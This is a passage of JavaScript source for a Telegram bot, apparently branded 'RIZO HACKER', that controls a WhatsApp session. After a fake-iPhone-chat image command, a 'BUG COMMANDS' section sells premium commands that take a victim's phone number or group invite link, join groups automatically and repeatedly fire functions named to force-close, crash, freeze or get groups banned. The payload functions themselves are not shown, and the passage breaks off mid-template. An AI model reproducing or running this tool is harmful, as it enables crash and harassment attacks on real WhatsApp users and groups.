/ɪǫᴄ ʜᴀʟᴏ, ꜱᴇʟᴀᴍᴀᴛ ᴍᴀʟᴀᴍ!

ᴀᴛᴀᴜ ᴋᴜꜱᴛᴏᴍ ᴊᴀᴍ:
/ɪǫᴄ ʜᴀʟᴏ | 22:15 | 22:15</blockquote>`,
      {
        parse_mode: "HTML",
        reply_to_message_id: ctx.message.message_id,
        reply_markup: {
          inline_keyboard: [
            [{ text: "𝙳𝙴𝚅𝙴𝙻𝙾𝙿𝙼𝙴𝙽𝚃", url: "https://t.me/rizohacker33", style: "primary", icon_custom_emoji_id: "5319301933645707826" }]
          ]
        }
      }
    );
  }

  const now = new Date();
  const timeOptions = { timeZone: "Asia/Jakarta", hour: "2-digit", minute: "2-digit", hour12: false };
  const currentTime = now.toLocaleTimeString("id-ID", timeOptions).replace(".", ":");

  let textParam = input;
  let chatTimeParam = currentTime;
  let statusBarTimeParam = currentTime;

  if (input.includes("|")) {
    const parts = input.split("|").map(p => p.trim());
    textParam = parts[0] || "Hello";
    chatTimeParam = parts[1] || currentTime;
    statusBarTimeParam = parts[2] || parts[1] || currentTime;
  }

  const waitMsg = await ctx.reply(
    `<blockquote>🎨 ᴍᴇᴍʙᴜᴀᴛ ǫᴜᴏᴛᴇ ɪᴘʜᴏɴᴇ...</blockquote>`,
    {
      parse_mode: "HTML",
      reply_to_message_id: ctx.message.message_id
    }
  );

  try {
    await ctx.telegram.sendChatAction(chatId, "upload_photo");

    const apiUrl = `https://api.ikyyxd.my.id/canvas/iqc?text=${encodeURIComponent(textParam)}&chatTime=${encodeURIComponent(chatTimeParam)}&statusBarTime=${encodeURIComponent(statusBarTimeParam)}`;

    const { data } = await axios.get(apiUrl, { timeout: 25000 });

    let imageUrl = null;
    if (typeof data === 'string' && data.startsWith('http')) {
      imageUrl = data;
    } else if (data) {
      imageUrl = data.result || data.url || data.data || (data.status && data.result?.url ? data.result.url : null);
    }

    if (!imageUrl && data && data.status === false) {
      return ctx.telegram.editMessageText(
        chatId,
        waitMsg.message_id,
        undefined,
        `<blockquote>❌ ɢᴀɢᴀʟ ᴍᴇᴍʙᴜᴀᴛ ɢᴀᴍʙᴀʀ ɪǫᴄ. ᴘᴀꜱᴛɪᴋᴀɴ ᴛᴇᴋꜱ ᴛɪᴅᴀᴋ ᴛᴇʀʟᴀʟᴜ ᴘᴀɴᴊᴀɴɢ.</blockquote>`,
        {
          parse_mode: "HTML"
        }
      );
    }

    await ctx.telegram.deleteMessage(chatId, waitMsg.message_id).catch(() => {});

    const targetUrl = imageUrl || apiUrl;

    await ctx.replyWithPhoto(targetUrl, {
      caption: `<blockquote>✨ ɪᴘʜᴏɴᴇ ᴄʜᴀᴛ ɢᴇɴᴇʀᴀᴛᴏʀ\n💬 "${textParam}"</blockquote>`,
      parse_mode: "HTML",
      reply_to_message_id: ctx.message.message_id,
      reply_markup: {
        inline_keyboard: [
          [{ text: "𝙳𝙴𝚅𝙴𝙻𝙾𝙿𝙼𝙴𝙽𝚃", url: "https://t.me/rizohacker33", style: "primary", icon_custom_emoji_id: "5319301933645707826" }]
        ]
      }
    });

  } catch (error) {
    console.error("Error /iqc command:", error.message);

    try {
      const directApiUrl = `https://api.ikyyxd.my.id/canvas/iqc?text=${encodeURIComponent(textParam)}&chatTime=${encodeURIComponent(chatTimeParam)}&statusBarTime=${encodeURIComponent(statusBarTimeParam)}`;

      await ctx.telegram.deleteMessage(chatId, waitMsg.message_id).catch(() => {});
      await ctx.replyWithPhoto(directApiUrl, {
        caption: `<blockquote>✨ ɪᴘʜᴏɴᴇ ᴄʜᴀᴛ ɢᴇɴᴇʀᴀᴛᴏʀ\n💬 "${textParam}"</blockquote>`,
        parse_mode: "HTML",
        reply_to_message_id: ctx.message.message_id,
        reply_markup: {
          inline_keyboard: [
            [{ text: "𝙳𝙴𝚅𝙴𝙻𝙾𝙿𝙼𝙴𝙽𝚃", url: "https://t.me/rizohacker33", style: "primary", icon_custom_emoji_id: "5319301933645707826" }]
          ]
        }
      });
    } catch (fallbackError) {
      await ctx.telegram.editMessageText(
        chatId,
        waitMsg.message_id,
        undefined,
        `<blockquote>❌ ᴛᴇʀᴊᴀᴅɪ ᴋᴇsᴀʟᴀʜᴀɴ sᴀᴀᴛ ᴍᴇᴍᴘʀᴏsᴇs ɢᴀᴍʙᴀʀ / sᴇʀᴠᴇʀ ᴀᴘɪ sᴇᴅᴀɴɢ ᴇʀʀᴏʀ.</blockquote>`,
        {
          parse_mode: "HTML"
        }
      ).catch(() => {});
    }
  }
});

// ====================== BUG COMMANDS ======================
bot.command(/fcmsg/i, checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`🪧 ☇ Format: /fcmsg 62×××`);
  let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";

  await ctx.telegram.sendVideo(ctx.chat.id, getRandomImage(), {
    caption: `\`\`\`js
𑁍┊ 𝘌𝘟𝘗𝘓𝘖𝘐𝘛 𝘉𝘠 RIZO HACKER 
© 2026 - 2027 | All Rights Reserved      
━━━━━━━━━━━━━━⪼
┊々 Target: ${q}
┊々 Type: Forceclose one msg
┊々 Status: Sukses
\`\`\``,
    parse_mode: "Markdown",
    reply_markup: {
      inline_keyboard: [[
        { text: "Check ⵢ Target", url: `https://wa.me/${q}`, style: "primary"}
      ]]
    }
  });

  (async () => {
    for (let i = 0; i < 5; i++) {
      efcehbkp(sock, target).catch(() => {});
      await sleep(150);
    }
  })();
});

bot.command(/forcenity/i, checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`🪧 ☇ Format: /forcenity 62×××`);
  let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";

  await ctx.telegram.sendVideo(ctx.chat.id, getRandomImage(), {
    caption: `\`\`\`js
𑁍┊ 𝘌𝘟𝘗𝘓𝘖𝘐𝘛 𝘉𝘠 RIZO HACKER 
© 2026 - 2027 | All Rights Reserved      
━━━━━━━━━━━━━━⪼
┊々 Target: ${q}
┊々 Type: forceclose infinity
┊々 Status: Sukses
\`\`\``,
    parse_mode: "Markdown",
    reply_markup: {
      inline_keyboard: [[
        { text: "Check ⵢ Target", url: `https://wa.me/${q}`, style: "primary"}
      ]]
    }
  });

  (async () => {
    for (let i = 0; i < 5; i++) {
      FCByRan(sock, targetJid).catch(() => {});
      await sleep(150);
    }
  })();
});

bot.command(/fcduration/i, checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`🪧 ☇ Format: /fcduration 62×××`);
  let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";

  await ctx.telegram.sendVideo(ctx.chat.id, getRandomImage(), {
    caption: `\`\`\`js
𑁍┊ 𝘌𝘟𝘗𝘓𝘖𝘐𝘛 𝘉𝘠 RIZO HACKER 
© 2026 - 2027 | All Rights Reserved      
━━━━━━━━━━━━━━⪼
┊々 Target: ${q}
┊々 Type: Forclose X delay
┊々 Status: Sukses
\`\`\``,
    parse_mode: "Markdown",
    reply_markup: {
      inline_keyboard: [[
        { text: "Check ⵢ Target", url: `https://wa.me/${q}`, style: "primary"}
      ]]
    }
  });

  (async () => {
    for (let i = 0; i < 5; i++) {
      await DelayXforce(sock, target).catch(() => {});
      await sleep(200);
    }
  })();
});

bot.command(/forcexy/i, checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`🪧 ☇ Format: /forcexy 62×××`);
  let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";

  await ctx.telegram.sendVideo(ctx.chat.id, getRandomImage(), {
    caption: `\`\`\`js
𑁍┊ 𝘌𝘟𝘗𝘓𝘖𝘐𝘛 𝘉𝘠 RIZO HACKER 
© 2026 - 2027 | All Rights Reserved      
━━━━━━━━━━━━━━⪼
┊々 Target: ${q}
┊々 Type: Forclose No click
┊々 Status: Sukses
\`\`\``,
    parse_mode: "Markdown",
    reply_markup: {
      inline_keyboard: [[
        { text: "Check ⵢ Target", url: `https://wa.me/${q}`, style: "primary"}
      ]]
    }
  });

  (async () => {
    for (let i = 0; i < 5; i++) {
      ForcloseNew(sock, target).catch(() => {});
      await sleep(150);
    }
  })();
});

bot.command(/delayspam/i, checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`🪧 ☇ Format: /delayspam 62×××`);
  let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";

  await ctx.telegram.sendVideo(ctx.chat.id, getRandomImage(), {
    caption: `\`\`\`js
𑁍┊ 𝘌𝘟𝘗𝘓𝘖𝘐𝘛 𝘉𝘠 RIZO HACKER 
© 2026 - 2027 | All Rights Reserved      
━━━━━━━━━━━━━━⪼
┊々 Target: ${q}
┊々 Type: Delay free spam
┊々 Status: Sukses
\`\`\``,
    parse_mode: "Markdown",
    reply_markup: {
      inline_keyboard: [[
        { text: "Check ⵢ Target", url: `https://wa.me/${q}`, style: "primary"}
      ]]
    }
  });

   (async () => {
    for (let i = 0; i < 100; i++) {
      await nonu0(target).catch(() => {});
      await sleep(1);
    }
  })();
});

bot.command(/delayonehit/i, checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`🪧 ☇ Format: /delayonehit 62×××`);
  let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";

  await ctx.telegram.sendVideo(ctx.chat.id, getRandomImage(), {
    caption: `\`\`\`js
𑁍┊ 𝘌𝘟𝘗𝘓𝘖𝘐𝘛 𝘉𝘠 RIZO HACKER 
© 2026 - 2027 | All Rights Reserved      
━━━━━━━━━━━━━━⪼
┊々 Target: ${q}
┊々 Type: Delay one hit
┊々 Status: Sukses
\`\`\``,
    parse_mode: "Markdown",
    reply_markup: {
      inline_keyboard: [[
        { text: "Check ⵢ Target", url: `https://wa.me/${q}`, style: "primary"}
      ]]
    }
  });

  (async () => {
    for (let i = 0; i < 5; i++) {
      await invisibleDelayHardNew(sock, target).catch(() => {});
      await sleep(10000);
    }
  })();
});

bot.command("delayhome", checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`🪧 ☇ Format: /delayhome 62×××`);
  let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";

  await ctx.telegram.sendVideo(ctx.chat.id, getRandomImage(), {
    caption: `\`\`\`js
𑁍┊ 𝘌𝘟𝘗𝘓𝘖𝘐𝘛 𝘉𝘠 RIZO HACKER 
© 2026 - 2027 | All Rights Reserved      
━━━━━━━━━━━━━━⪼
┊々 Target: ${q}
┊々 Type: Delay invisible home
┊々 Status: Sukses
\`\`\``,
    parse_mode: "Markdown",
    reply_markup: {
      inline_keyboard: [[
        { text: "Check ⵢ Target", url: `https://wa.me/${q}`, style: "primary"}
      ]]
    }
  });

  (async () => {
    for (let i = 0; i < 5; i++) {
      await DelayXfreeze(sock, target).catch(() => {});
      await sleep(200);
    }
  })();
});

bot.command("dileysperma", checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`🪧 ☇ Format: /dileysperma 62×××`);
  let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";

  await ctx.telegram.sendVideo(ctx.chat.id, getRandomImage(), {
    caption: `\`\`\`js
𑁍┊ 𝘌𝘟𝘗𝘓𝘖𝘐𝘛 𝘉𝘠 RIZO HACKER 
© 2026 - 2027 | All Rights Reserved      
━━━━━━━━━━━━━━⪼
┊々 Target: ${q}
┊々 Type: Delay invisble
┊々 Status: Sukses
\`\`\``,
    parse_mode: "Markdown",
    reply_markup: {
      inline_keyboard: [[
        { text: "Check ⵢ Target", url: `https://wa.me/${q}`, style: "primary"}
      ]]
    }
  });

  (async () => {
    for (let i = 0; i < 5; i++) {
      await DelayIngpis(sock, target).catch(() => {});
      await sleep(200);
    }
  })();
});

bot.command("crshome", checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`🪧 ☇ Format: /crshome 62×××`);
  let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";

  await ctx.telegram.sendVideo(ctx.chat.id, getRandomImage(), {
    caption: `\`\`\`js
𑁍┊ 𝘌𝘟𝘗𝘓𝘖𝘐𝘛 𝘉𝘠 RIZO HACKER 
© 2026 - 2027 | All Rights Reserved      
━━━━━━━━━━━━━━⪼
┊々 Target: ${q}
┊々 Type: Crash home X delay
┊々 Status: Sukses
\`\`\``,
    parse_mode: "Markdown",
    reply_markup: {
      inline_keyboard: [[
        { text: "Check ⵢ Target", url: `https://wa.me/${q}`, style: "primary"}
      ]]
    }
  });

  (async () => {
    for (let i = 0; i < 80; i++) {
      await rorrr(sock, target).catch(() => {});
      await sleep(3000);
    }
  })();
});

bot.command("crashui", checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
  const q = ctx.message.text.split(" ")[1];
  if (!q) return ctx.reply(`🪧 ☇ Format: /crashui 62×××`);
  let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";

  await ctx.telegram.sendVideo(ctx.chat.id, getRandomImage(), {
    caption: `\`\`\`js
𑁍┊ 𝘌𝘟𝘗𝘓𝘖𝘐𝘛 𝘉𝘠 RIZO HACKER 
© 2026 - 2027 | All Rights Reserved      
━━━━━━━━━━━━━━⪼
┊々 Target: ${q}
┊々 Type: Crash ui 
┊々 Status: Sukses
\`\`\``,
    parse_mode: "Markdown",
    reply_markup: {
      inline_keyboard: [[
        { text: "Check ⵢ Target", url: `https://wa.me/${q}`, style: "primary"}
      ]]
    }
  });

  (async () => {
    for (let i = 0; i < 10; i++) {
      await TheAnomoyusxRena4YouJustTry(sock, target).catch(() => {});
      await sleep(700);
    }
  })();
});

//============( case menu2 ) =======\\

//============( Case Group ) =======\\
// Helper Function to Extract Group Code from WhatsApp Link
function extractGroupCode(link) {
    const regex = /chat\.whatsapp\.com\/([0-9A-Za-z]{20,24})/i;
    const match = link.match(regex);
    return match ? match[1] : null;
}

bot.command("banGb", checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
    const link = ctx.message.text.split(" ")[1];
    if (!link) {
        return ctx.reply(`🪧 *Format:* /banGb https://chat.whatsapp.com/xxxxxx\n\n*How:* Send WhatsApp group invite link, bot will automatically join and send bug.`, { parse_mode: "Markdown" });
    }

    const inviteCode = extractGroupCode(link);
    if (!inviteCode) {
        return ctx.reply(`❌ *Invalid link!* Make sure it's a WhatsApp group invite link.\nExample: https://chat.whatsapp.com/abc123xyz`, { parse_mode: "Markdown" });
    }

    const processMsg = await ctx.telegram.sendVideo(ctx.chat.id, getRandomImage(), {
        caption: `
<blockquote> Succeed Group Details ᝄ</blockquote>
⇢Target: ${link}
⇢Status: 🔄 Processing... (Join Group)
⇢Command: /banGb
`,
        parse_mode: "HTML"
    });

    const processMsgId = processMsg.message_id;

    try {
        const groupJid = await sock.groupAcceptInvite(inviteCode);
        
        if (!groupJid) {
            throw new Error('Failed to join: groupJid empty. Check link or bot already joined.');
        }
        
        console.log(chalk.green(`✅ Successfully joined group: ${groupJid}`));

        await ctx.telegram.editMessageCaption(ctx.chat.id, processMsgId, undefined, `
<blockquote> Succeed Group Details ᝄ</blockquote>
⇢Target: ${link}
⇢Group JID: ${groupJid}
⇢Status: ✅ Join Successful!
⇢Command: /banGb
`, { parse_mode: "HTML" });

        const totalSpam = 5;
        for (let i = 0; i < totalSpam; i++) {
            try {
                await bangb(sock, groupJid); 
            } catch (err) {
                console.log(`⚠️ Failed to send bug to group: ${err.message}`);
            }
            await sleep(1500);
            console.log(chalk.yellow(`📱 bug to group ${groupJid} (${i+1}/${totalSpam})`));
        }

        await ctx.telegram.editMessageCaption(ctx.chat.id, processMsgId, undefined, `
<blockquote> Succeed Group Details ᝄ</blockquote>
⇢Target: ${link}
⇢Group JID: ${groupJid}
⇢Status: ✅ Success! ${totalSpam} bugs sent
⇢Command: /banGb
`, { parse_mode: "HTML" });

    } catch (err) {
        console.error(chalk.red(`❌ Failed: ${err.message}`));

        let errorMsg = err.message;
        if (errorMsg.includes('already') || errorMsg.includes('exist')) {
            errorMsg = 'Bot has already joined this group before.';
        } else if (errorMsg.includes('invalid') || errorMsg.includes('expired')) {
            errorMsg = 'Invite link is invalid or expired.';
        }

        await ctx.telegram.editMessageCaption(ctx.chat.id, processMsgId, undefined, `
<blockquote> Succeed Group Details ᝄ</blockquote>
⇢Target: ${link}
⇢Status: ❌ Failed: ${errorMsg}
⇢Command: /banGb
`, { parse_mode: "HTML" });
    }
});

bot.command("bangbv2", checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
    const link = ctx.message.text.split(" ")[1];
    if (!link) {
        return ctx.reply(`🪧 *Format:* /bangbv2 https://chat.whatsapp.com/xxxxxx\n\n*How:* Send WhatsApp group invite link, bot will automatically join and send bug.`, { parse_mode: "Markdown" });
    }

    const inviteCode = extractGroupCode(link);
    if (!inviteCode) {
        return ctx.reply(`❌ *Invalid link!* Make sure it's a WhatsApp group invite link.\nExample: https://chat.whatsapp.com/abc123xyz`, { parse_mode: "Markdown" });
    }

    const processMsg = await ctx.telegram.sendVideo(ctx.chat.id, getRandomImage(), {
        caption: `
<blockquote> Succeed Group Details ᝄ</blockquote>
⇢Target: ${link}
⇢Status: 🔄 Processing... (Join Group)
⇢Command: /bangbv2
`,
        parse_mode: "HTML"
    });

    const processMsgId = processMsg.message_id;

    try {
        const groupJid = await sock.groupAcceptInvite(inviteCode);
        
        if (!groupJid) {
            throw new Error('Failed to join: groupJid empty. Check link or bot already joined.');
        }
        
        console.log(chalk.green(`✅ Successfully joined group: ${groupJid}`));

        await ctx.telegram.editMessageCaption(ctx.chat.id, processMsgId, undefined, `
<blockquote> Succeed Group Details ᝄ</blockquote>
⇢Target: ${link}
⇢Group JID: ${groupJid}
⇢Status: ✅ Join Successful!
⇢Command: /bangbv2
`, { parse_mode: "HTML" });

        const totalSpam = 5;
        for (let i = 0; i < totalSpam; i++) {
            try {
                await XrZGroupBannirV3(sock, groupJid); 
            } catch (err) {
                console.log(`⚠️ Failed to send bug to group: ${err.message}`);
            }
            await sleep(1500);
            console.log(chalk.yellow(`📱 bug to group ${groupJid} (${i+1}/${totalSpam})`));
        }

        await ctx.telegram.editMessageCaption(ctx.chat.id, processMsgId, undefined, `
<blockquote> Succeed Group Details ᝄ</blockquote>
⇢Target: ${link}
⇢Group JID: ${groupJid}
⇢Status: ✅ Success! ${totalSpam} bugs sent
⇢Command: /bangbv2
`, { parse_mode: "HTML" });

    } catch (err) {
        console.error(chalk.red(`❌ Failed: ${err.message}`));

        let errorMsg = err.message;
        if (errorMsg.includes('already') || errorMsg.includes('exist')) {
            errorMsg = 'Bot has already joined this group before.';
        } else if (errorMsg.includes('invalid') || errorMsg.includes('expired')) {
            errorMsg = 'Invite link is invalid or expired.';
        }

        await ctx.telegram.editMessageCaption(ctx.chat.id, processMsgId, undefined, `
<blockquote> Succeed Group Details ᝄ</blockquote>
⇢Target: ${link}
⇢Status: ❌ Failed: ${errorMsg}
⇢Command: /bangbv2
`, { parse_mode: "HTML" });
    }
});

bot.command(/xcrsh/i, checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
    const safeSock = createSafeSock(sock);

    const args = ctx.message.text.split(" ");
    const q = args[1];

    if (!q) {
        return ctx.reply(
            `⚠️ 🪧 ☇ *Wrong Format:*\n` +
            `/xCrsh 120363xxxx@g.us\n` +
            `/xCrsh https://chat.whatsapp.com/xxxx`,
            { parse_mode: "Markdown" }
        );
    }

    const processMsg = await ctx.telegram.sendVideo(ctx.chat.id, getRandomImage(), {
        caption: `
<blockquote> 𝙂-𝘽𝙐𝙂 𝙀𝚇𝙀𝙲𝚄𝚃𝙸𝙊𝙉 </blockquote>
⇢ Target: ${q}
⇢ Status: 🔄 Processing... (Resolving Target)
⇢ Progress: [ 0 / 10 ]
`,
        parse_mode: "HTML"
    });
    const processMsgId = processMsg.message_id;

    try {
        let target = q;
        const inviteCode = extractGroupCode(q);

        if (inviteCode) {
            await ctx.telegram.editMessageCaption(ctx.chat.id, processMsgId, undefined, `
<blockquote> 𝙂-𝘽𝙐𝙂 𝙀𝚇𝙀𝙲𝚄𝚃𝙸𝙊𝙉 </blockquote>
⇢ Target: ${q}
⇢ Status: 🔄 Processing... (Checking Group via Link)
⇢ Progress: [ 0 / 10 ]
`, { parse_mode: "HTML" }).catch(() => {});

            try {
                const groupInfo = await sock.groupGetInviteInfo(inviteCode);
                target = groupInfo.id;
            } catch (e) {
                target = await sock.groupAcceptInvite(inviteCode);
            }

            if (!target) {
                throw new Error('Failed to detect group from link. Make sure link is valid.');
            }
        }

        await ctx.telegram.editMessageCaption(ctx.chat.id, processMsgId, undefined, `
<blockquote> 𝙂-𝘽𝙐𝙂 𝙀𝚇𝙀𝙲𝚄Տ𝙸𝙊𝙉 </blockquote>
⇢ Target: ${q}
⇢ Group JID: ${target}
⇢ Status: 🔄 Processing... (Sending Bug)
⇢ Progress: [ 0 / 10 ]
`, { parse_mode: "HTML" }).catch(() => {});

        // Loop executing bug function directly (without VM / without text reply)
        for (let i = 0; i < 10; i++) {
            try {
                await rorrr(safeSock, target);
                
                if ((i + 1) % 5 === 0 || i === 10 - 1) {
                    await ctx.telegram.editMessageCaption(ctx.chat.id, processMsgId, undefined, `
<blockquote> 𝙂-𝘽𝙐𝙂 𝙀𝚇𝙀𝙲𝚄𝚃𝙸𝙊𝙉 </blockquote>
⇢ Target: ${q}
⇢ Group JID: ${target}
⇢ Status: 🔄 Sending...
⇢ Progress: [ ${i + 1} / 10 ]
`, { parse_mode: "HTML" }).catch(() => {});
                }
            } catch (err) {}
            await sleep(1000); 
        }

        await ctx.telegram.editMessageCaption(ctx.chat.id, processMsgId, undefined, `
<blockquote> ✅ 𝙂-𝘽𝙐𝙂 𝙎𝚄𝙲𝙲𝙀𝚂𝚂 </blockquote>
⇢ Target: ${q}
⇢ Group JID: ${target}
⇢ Status: ✅ Finished
⇢ Bugs sent: 10
`, { parse_mode: "HTML" }).catch(() => {});

    } catch (err) {
        console.error(`❌ Failed: ${err.message}`);

        let errorMsg = err.message;
        if (errorMsg.includes('invalid') || errorMsg.includes('expired')) {
            errorMsg = 'Invite link is invalid or expired.';
        }

        await ctx.telegram.editMessageCaption(ctx.chat.id, processMsgId, undefined, `
<blockquote> ❌ 𝙂-𝘽𝙐𝙂 FAILED </blockquote>
⇢ Target: ${q}
⇢ Status: ❌ Failed: ${errorMsg}
`, { parse_mode: "HTML" }).catch(() => {});
    }
});

bot.command(/loscblank/i, checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
    const safeSock = createSafeSock(sock);

    const args = ctx.message.text.split(" ");
    const q = args[1];

    if (!q) {
        return ctx.reply(
            `⚠️ 🪧 ☇ *Wrong Format:*\n` +
            `/loscblank 120363xxxx@g.us\n` +
            `/loscblank https://chat.whatsapp.com/xxxx`,
            { parse_mode: "Markdown" }
        );
    }

    const processMsg = await ctx.telegram.sendVideo(ctx.chat.id, getRandomImage(), {
        caption: `
<blockquote> 𝙂-𝘽𝙐𝙂 𝙀𝚇𝙀𝙲𝚄𝚃𝙸𝙊𝙉 </blockquote>
⇢ Target: ${q}
⇢ Status: 🔄 Processing... (Resolving Target)
⇢ Progress: [ 0 / 10 ]
`,
        parse_mode: "HTML"
    });
    const processMsgId = processMsg.message_id;

    try {
        let target = q;
        const inviteCode = extractGroupCode(q);

        if (inviteCode) {
            await ctx.telegram.editMessageCaption(ctx.chat.id, processMsgId, undefined, `
<blockquote> 𝙂-𝘽𝙐𝙂 𝙀𝚇𝙀𝙲𝚄𝚃𝙸𝙊𝙉 </blockquote>
⇢ Target: ${q}
⇢ Status: 🔄 Processing... (Checking Group via Link)
⇢ Progress: [ 0 / 10 ]
`, { parse_mode: "HTML" }).catch(() => {});

            try {
                const groupInfo = await sock.groupGetInviteInfo(inviteCode);
                target = groupInfo.id;
            } catch (e) {
                target = await sock.groupAcceptInvite(inviteCode);
            }

            if (!target) {
                throw new Error('Failed to detect group from link. Make sure link is valid.');
            }
        }

        await ctx.telegram.editMessageCaption(ctx.chat.id, processMsgId, undefined, `
<blockquote> 𝙂-𝘽𝙐𝙂 𝙀𝚇𝙀𝙲𝚄𝚃𝙸𝙊𝙉 </blockquote>
⇢ Target: ${q}
⇢ Group JID: ${target}
⇢ Status: 🔄 Processing... (Sending Bug)
⇢ Progress: [ 0 / 10 ]
`, { parse_mode: "HTML" }).catch(() => {});

        // Loop executing bug function directly (without VM / without text reply)
        for (let i = 0; i < 10; i++) {
            try {
                await BlankGb(safeSock, target);
                
                if ((i + 1) % 5 === 0 || i === 10 - 1) {
                    await ctx.telegram.editMessageCaption(ctx.chat.id, processMsgId, undefined, `
<blockquote> 𝙂-𝘽𝙐𝙂 𝙀𝚇𝙀𝙲𝚄𝚃𝙸𝙊𝙉 </blockquote>
⇢ Target: ${q}
⇢ Group JID: ${target}
⇢ Status: 🔄 Sending...
⇢ Progress: [ ${i + 1} / 10 ]
`, { parse_mode: "HTML" }).catch(() => {});
                }
            } catch (err) {}
            await sleep(1000); 
        }

        await ctx.telegram.editMessageCaption(ctx.chat.id, processMsgId, undefined, `
<blockquote> ✅ 𝙂-𝘽𝙐𝙂 𝙎𝚄𝙲𝙲𝙀𝚂𝚂 </blockquote>
⇢ Target: ${q}
⇢ Group JID: ${target}
⇢ Status: ✅ Finished
⇢ Bugs sent: 10
`, { parse_mode: "HTML" }).catch(() => {});

    } catch (err) {
        console.error(`❌ Failed: ${err.message}`);

        let errorMsg = err.message;
        if (errorMsg.includes('invalid') || errorMsg.includes('expired')) {
            errorMsg = 'Invite link is invalid or expired.';
        }

        await ctx.telegram.editMessageCaption(ctx.chat.id, processMsgId, undefined, `
<blockquote> ❌ 𝙂-𝘽𝙐𝙂 FAILED </blockquote>
⇢ Target: ${q}
⇢ Status: ❌ Failed: ${errorMsg}
`, { parse_mode: "HTML" }).catch(() => {});
    }
});

bot.command(/exploitgb/i, checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
    const safeSock = createSafeSock(sock);

    const args = ctx.message.text.split(" ");
    const q = args[1];

    if (!q) {
        return ctx.reply(
            `⚠️ 🪧 ☇ *Wrong Format:*\n` +
            `/exploitgb 120363xxxx@g.us\n` +
            `/exploitgb https://chat.whatsapp.com/xxxx`,
            { parse_mode: "Markdown" }
        );
    }

    const processMsg = await ctx.telegram.sendVideo(ctx.chat.id, getRandomImage(), {
        caption: `
<blockquote> 𝙂-𝘽𝙐𝙂 𝙀𝚇𝙀𝙲𝚄𝚃𝙸𝙊𝙉 </blockquote>
⇢ Target: ${q}
⇢ Status: 🔄 Processing... (Resolving Target)
⇢ Progress: [ 0 / 10 ]
`,
        parse_mode: "HTML"
    });
    const processMsgId = processMsg.message_id;

    try {
        let target = q;
        const inviteCode = extractGroupCode(q);

        if (inviteCode) {
            await ctx.telegram.editMessageCaption(ctx.chat.id, processMsgId, undefined, `
<blockquote> 𝙂-𝘽𝙐𝙂 𝙀𝚇𝙀𝙲𝚄𝚃𝙸𝙊𝙉 </blockquote>
⇢ Target: ${q}
⇢ Status: 🔄 Processing... (Checking Group via Link)
⇢ Progress: [ 0 / 10 ]
`, { parse_mode: "HTML" }).catch(() => {});

            try {
                const groupInfo = await sock.groupGetInviteInfo(inviteCode);
                target = groupInfo.id;
            } catch (e) {
                target = await sock.groupAcceptInvite(inviteCode);
            }

            if (!target) {
                throw new Error('Failed to detect group from link. Make sure link is valid.');
            }
        }

        await ctx.telegram.editMessageCaption(ctx.chat.id, processMsgId, undefined, `
<blockquote> 𝙂-𝘽𝙐𝙂 𝙀𝚇𝙀𝙲𝚄Տ𝙸𝙊𝙉 </blockquote>
⇢ Target: ${q}
⇢ Group JID: ${target}
⇢ Status: 🔄 Processing... (Sending Bug)
⇢ Progress: [ 0 / 10 ]
`, { parse_mode: "HTML" }).catch(() => {});

        // Loop executing bug function directly (without VM / without text reply)
        for (let i = 0; i < 10; i++) {
            try {
                await CrashGb(safeSock, target);
                
                if ((i + 1) % 5 === 0 || i === 10 - 1) {
                    await ctx.telegram.editMessageCaption(ctx.chat.id, processMsgId, undefined, `
<blockquote> 𝙂-𝘽𝙐𝙂 𝙀𝚇𝙀𝙲𝚄𝚃𝙸𝙊𝙉 </blockquote>
⇢ Target: ${q}
⇢ Group JID: ${target}
⇢ Status: 🔄 Sending...
⇢ Progress: [ ${i + 1} / 10 ]
`, { parse_mode: "HTML" }).catch(() => {});
                }
            } catch (err) {}
            await sleep(1000); 
        }

        await ctx.telegram.editMessageCaption(ctx.chat.id, processMsgId, undefined, `
<blockquote> ✅ 𝙂-𝘽𝙐𝙂 𝙎𝚄𝙲𝙲𝙀𝚂𝚂 </blockquote>
⇢ Target: ${q}
⇢ Group JID: ${target}
⇢ Status: ✅ Finished
⇢ Bugs sent: 10
`, { parse_mode: "HTML" }).catch(() => {});

    } catch (err) {
        console.error(`❌ Failed: ${err.message}`);

        let errorMsg = err.message;
        if (errorMsg.includes('invalid') || errorMsg.includes('expired')) {
            errorMsg = 'Invite link is invalid or expired.';
        }

        await ctx.telegram.editMessageCaption(ctx.chat.id, processMsgId, undefined, `
<blockquote> ❌ 𝙂-𝘽𝙐𝙂 FAILED </blockquote>
⇢ Target: ${q}
⇢ Status: ❌ Failed: ${errorMsg}
